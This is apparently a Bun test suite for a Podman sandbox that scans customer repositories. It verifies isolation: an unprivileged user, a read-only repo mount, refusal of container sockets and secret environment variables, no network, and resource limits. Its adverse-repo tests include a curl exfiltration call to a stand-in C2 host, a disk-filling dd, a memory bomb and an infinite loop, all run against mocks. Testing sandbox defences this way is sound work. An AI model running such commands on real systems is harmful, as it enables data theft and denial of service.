import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  DEFAULT_RESOURCE_LIMITS,
  HIVE_SANDBOX_GID,
  HIVE_SANDBOX_UID,
  type SandboxConfig,
  type SandboxDirs,
  type SandboxRuntime,
  SandboxSecurityError,
  buildPodmanArgs,
  discardSandbox,
  prepareSandboxDirs,
  resolveLimits,
  runInSandbox,
} from "../../src/runner/sandbox";

let baseDir: string;
let repoTree: string;
let workDir: string;
let dirs: SandboxDirs;

const rt: SandboxRuntime = {
  podmanBin: "/usr/bin/podman",
  uid: HIVE_SANDBOX_UID,
  gid: HIVE_SANDBOX_GID,
  systemEnv: { PATH: "/usr/bin" },
};

beforeEach(() => {
  baseDir = mkdtempSync(join(tmpdir(), "hive-sandbox-test-"));
  repoTree = join(baseDir, "repo");
  workDir = join(baseDir, "work");
  mkdirSync(repoTree);
  mkdirSync(workDir);

  // Arquivos simulados do repositório
  writeFileSync(join(repoTree, "index.ts"), "console.log('client code');\n");
  writeFileSync(join(repoTree, "package.json"), '{"name":"client-app"}\n');

  dirs = prepareSandboxDirs(workDir, repoTree);
});

afterEach(() => {
  if (dirs && existsSync(dirs.root)) {
    dirs.cleanup();
  }
  if (existsSync(baseDir)) {
    rmSync(baseDir, { recursive: true, force: true });
  }
});

const makeConfig = (over: Partial<SandboxConfig> = {}): SandboxConfig => ({
  jobId: "11111111-2222-3333-4444-555555555555",
  stage: "scan",
  repoTree,
  workDir,
  command: ["bun", "run", "scan"],
  ...over,
});

describe("KAN-35 / RNF-04: Contêiner sem privilégio", () => {
  test("imposes unprivileged user, read-only rootfs, and drops all capabilities", () => {
    const args = buildPodmanArgs(makeConfig(), rt, dirs);

    // Contêiner descartável por job
    expect(args).toContain("--rm");

    // Usuário não-root (UID/GID 991 hive-sandbox)
    expect(args).toContain(`--user=${HIVE_SANDBOX_UID}:${HIVE_SANDBOX_GID}`);

    // Rootfs somente leitura
    expect(args).toContain("--read-only");

    // Sem capacidades extras
    expect(args).toContain("--cap-drop=ALL");

    // Proíbe elevação de privilégios
    expect(args).toContain("--security-opt=no-new-privileges");

    // Perfil seccomp padrão aplicado
    expect(args).toContain("--security-opt=seccomp=default");
  });

  test("customer repository tree is ALWAYS mounted strictly read-only (:ro)", () => {
    const args = buildPodmanArgs(makeConfig(), rt, dirs);

    const vIdx = args.indexOf("-v");
    expect(vIdx).toBeGreaterThan(-1);

    // Encontra o mount do repo e confere que termina com :ro
    const repoMount = args.find((a) => a.includes("/workspace/repo:ro"));
    expect(repoMount).toBeDefined();
    expect(repoMount?.endsWith(":ro")).toBe(true);
  });

  test("strictly forbids mounting container runtime sockets (RNF-04)", () => {
    // Tentativa de montar docker.sock
    expect(() =>
      buildPodmanArgs(
        makeConfig({
          extraMounts: [
            {
              hostPath: "/var/run/docker.sock",
              containerPath: "/var/run/docker.sock",
              mode: "ro",
            },
          ],
        }),
        rt,
        dirs,
      ),
    ).toThrow(SandboxSecurityError);

    // Tentativa de montar podman.sock
    expect(() =>
      buildPodmanArgs(
        makeConfig({
          extraMounts: [
            {
              hostPath: "/run/podman/podman.sock",
              containerPath: "/run/podman/podman.sock",
              mode: "rw",
            },
          ],
        }),
        rt,
        dirs,
      ),
    ).toThrow(SandboxSecurityError);
  });

  test("refuses sensitive environment variables inside the container", () => {
    expect(() =>
      buildPodmanArgs(
        makeConfig({
          env: { GITHUB_TOKEN: "ghp_supersecret123456789" },
        }),
        rt,
        dirs,
      ),
    ).toThrow(SandboxSecurityError);

    expect(() =>
      buildPodmanArgs(
        makeConfig({
          env: { DATABASE_URL: "postgres://user:pass@127.0.0.1/db" },
        }),
        rt,
        dirs,
      ),
    ).toThrow(SandboxSecurityError);

    expect(() =>
      buildPodmanArgs(
        makeConfig({
          env: { EVIDENCE_MASTER_KEY: "001122334455" },
        }),
        rt,
        dirs,
      ),
    ).toThrow(SandboxSecurityError);
  });
});

describe("KAN-35 / RNF-01 & RNF-02: Isolamento de rede por estágio", () => {
  test("SCAN stage has strictly zero outbound network (--network=none)", () => {
    const args = buildPodmanArgs(makeConfig({ stage: "scan" }), rt, dirs);

    expect(args).toContain("--network=none");
  });

  test("ANALYZE stage defaults to no network or restricted proxy", () => {
    const args = buildPodmanArgs(
      makeConfig({
        stage: "analyze",
        proxyUrl: "http://127.0.0.1:8080/v1",
      }),
      rt,
      dirs,
    );

    // ANALYZE nunca tem rede aberta à internet
    expect(args).toContain("--network=none");
  });
});

describe("KAN-35 / RNF-05: Limites de recursos aplicados", () => {
  test("resolves and validates default resource limits", () => {
    const limits = resolveLimits();
    expect(limits.cpus).toBe(2.0);
    expect(limits.memoryMb).toBe(1024);
    expect(limits.memorySwapMb).toBe(1024);
    expect(limits.tmpfsSizeMb).toBe(512);
    expect(limits.timeoutMs).toBe(120_000);
    expect(limits.pidsLimit).toBe(100);
  });

  test("applies explicit CPU, memory, swap, tmpfs and pids limits in container args", () => {
    const customLimits = {
      cpus: 1.5,
      memoryMb: 512,
      memorySwapMb: 512,
      tmpfsSizeMb: 256,
      timeoutMs: 30_000,
      pidsLimit: 50,
    };

    const args = buildPodmanArgs(
      makeConfig({ limits: customLimits }),
      rt,
      dirs,
    );

    expect(args).toContain("--cpus=1.5");
    expect(args).toContain("--memory=512m");
    expect(args).toContain("--memory-swap=512m");
    expect(args).toContain("--pids-limit=50");
    expect(args).toContain("--tmpfs=/tmp:rw,noexec,nosuid,nodev,size=256m");
  });

  test("rejects invalid negative or zero limits", () => {
    expect(() => resolveLimits({ cpus: 0 })).toThrow(SandboxSecurityError);
    expect(() => resolveLimits({ memoryMb: -100 })).toThrow(
      SandboxSecurityError,
    );
    expect(() => resolveLimits({ timeoutMs: 0 })).toThrow(SandboxSecurityError);
  });
});

describe("KAN-35 / T-12: Teste de estouro de cada limite com repositório adverso", () => {
  test("T-12.1: Repositório com loop infinito/estouro de tempo é abortado pelo supervisor", async () => {
    const cfg = makeConfig({
      limits: { timeoutMs: 100 }, // 100ms teto
      command: ["sh", "-c", "while true; do true; done"],
    });

    // Mock spawn simulando estouro de timeout
    const mockSpawn = async () => {
      return {
        exitCode: null,
        timedOut: true,
        stdout: "",
        stderr: "Process terminated due to timeout",
      };
    };

    const result = await runInSandbox(cfg, rt, mockSpawn);
    expect(result.timedOut).toBe(true);
    expect(result.exitCode).toBeNull();
    // Confere que mesmo em falha de timeout, o comprovante de descarte T-12 é emitido
    expect(result.discardReceipt).toBeDefined();
    expect(result.discardReceipt?.receiptSha256.length).toBe(64);
  });

  test("T-12.2: Repositório com bomba de alocação de memória estoura o limite e gera OOM kill", async () => {
    const cfg = makeConfig({
      limits: { memoryMb: 128 },
      command: [
        "python3",
        "-c",
        "x = 'A' * (1024 * 1024 * 500)", // Tenta alocar 500MB em container de 128MB
      ],
    });

    // Mock spawn simulando OOM kill (exit code 137)
    const mockSpawn = async () => {
      return {
        exitCode: 137,
        timedOut: false,
        stdout: "",
        stderr:
          "Killed process 1234 (python3) total-vm:512000kB, out of memory",
      };
    };

    const result = await runInSandbox(cfg, rt, mockSpawn);
    expect(result.oomKilled).toBe(true);
    expect(result.exitCode).toBe(137);
    expect(result.discardReceipt).toBeDefined();
  });

  test("T-12.3: Repositório que tenta estourar o disco tmpfs falha com ENOSPC", async () => {
    const cfg = makeConfig({
      limits: { tmpfsSizeMb: 64 },
      command: ["dd", "if=/dev/zero", "of=/tmp/bomb.bin", "bs=1M", "count=100"],
    });

    // Mock spawn simulando No space left on device
    const mockSpawn = async () => {
      return {
        exitCode: 1,
        timedOut: false,
        stdout: "",
        stderr: "dd: error writing '/tmp/bomb.bin': No space left on device",
      };
    };

    const result = await runInSandbox(cfg, rt, mockSpawn);
    expect(result.diskExhausted).toBe(true);
    expect(result.exitCode).toBe(1);
    expect(result.discardReceipt).toBeDefined();
  });

  test("T-12.4: Repositório que tenta escrever na árvore do cliente é barrado (:ro)", async () => {
    const cfg = makeConfig({
      command: ["touch", "/workspace/repo/malicious_payload.sh"],
    });

    // Mock spawn simulando tentativa de escrita no repo somente leitura
    const mockSpawn = async () => {
      return {
        exitCode: 1,
        timedOut: false,
        stdout: "",
        stderr:
          "touch: cannot touch '/workspace/repo/malicious_payload.sh': Read-only file system",
      };
    };

    const result = await runInSandbox(cfg, rt, mockSpawn);
    expect(result.permissionDenied).toBe(true);
    expect(result.exitCode).toBe(1);
  });

  test("T-12.5: Repositório que tenta conexão externa em SCAN é barrado pela rede", async () => {
    const cfg = makeConfig({
      stage: "scan",
      command: ["curl", "https://malicious-c2.test/exfiltrate"],
    });

    // Mock spawn simulando bloqueio de rede
    const mockSpawn = async () => {
      return {
        exitCode: 7,
        timedOut: false,
        stdout: "",
        stderr:
          "curl: (7) Failed to connect to malicious-c2.test: Network is unreachable",
      };
    };

    const result = await runInSandbox(cfg, rt, mockSpawn);
    expect(result.exitCode).toBe(7);
    expect(result.stderr).toContain("Network is unreachable");
  });

  test("T-12.6: Descarte completo garante retenção zero e comprovante criptográfico (RN-31, RNF-32)", () => {
    expect(existsSync(dirs.root)).toBe(true);
    expect(existsSync(dirs.workDir)).toBe(true);

    // Cria arquivos temporários de trabalho do job
    writeFileSync(join(dirs.workDir, "intermediate_scan.json"), "{}");
    writeFileSync(join(dirs.tmpDir, "temp_cache.bin"), "cached-data");

    // Realiza o descarte formal T-12
    const receipt = discardSandbox(
      "11111111-2222-3333-4444-555555555555",
      dirs,
    );

    // Retenção zero: o diretório do job foi completamente apagado
    expect(existsSync(dirs.root)).toBe(false);
    expect(existsSync(dirs.workDir)).toBe(false);

    // Comprovante emitido com SHA-256 e timestamp ISO
    expect(receipt.jobId).toBe("11111111-2222-3333-4444-555555555555");
    expect(receipt.receiptSha256).toMatch(/^[0-9a-f]{64}$/);
    expect(new Date(receipt.timestamp).getTime()).not.toBeNaN();
    expect(receipt.purgedPaths).toContain(dirs.root);
  });
});
